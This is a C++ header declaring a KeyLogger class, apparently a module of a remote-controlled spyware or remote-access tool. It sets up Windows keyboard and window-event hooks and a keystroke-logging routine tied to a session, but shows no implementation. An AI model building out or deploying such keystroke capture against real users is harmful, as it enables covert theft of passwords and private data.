#pragma once    
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <windows.h>
#include <atomic>
#include <string>
#include <iostream>
#include <memory>

#include "common/iprocess.hpp"

class Session; // Forward declaration
class KeyLogger : public IProcess {
    std::weak_ptr<Session> m_session;
    std::atomic<bool> m_running;

    HHOOK m_hook;
    HWINEVENTHOOK m_winHook;
    static KeyLogger* m_instance;
public:
    KeyLogger(std::weak_ptr<Session> session);
    ~KeyLogger();
public:
    void start(const std::string& sub_action, const std::vector<std::string>& args) override;
    void stop(const std::string& sub_action, const std::vector<std::string>& args) override;
    void run(const std::string& sub_action, const std::vector<std::string>& args) override;
private:
    static void log_keystroke(int key);
    static LRESULT CALLBACK keyboard_proc(int nCode, WPARAM wParam, LPARAM lParam);
    static void CALLBACK winevent_proc(HWINEVENTHOOK hook, DWORD event, HWND hwnd, LONG idObject, LONG idChild, DWORD dwEventThread, DWORD dwmsEventTime);
};
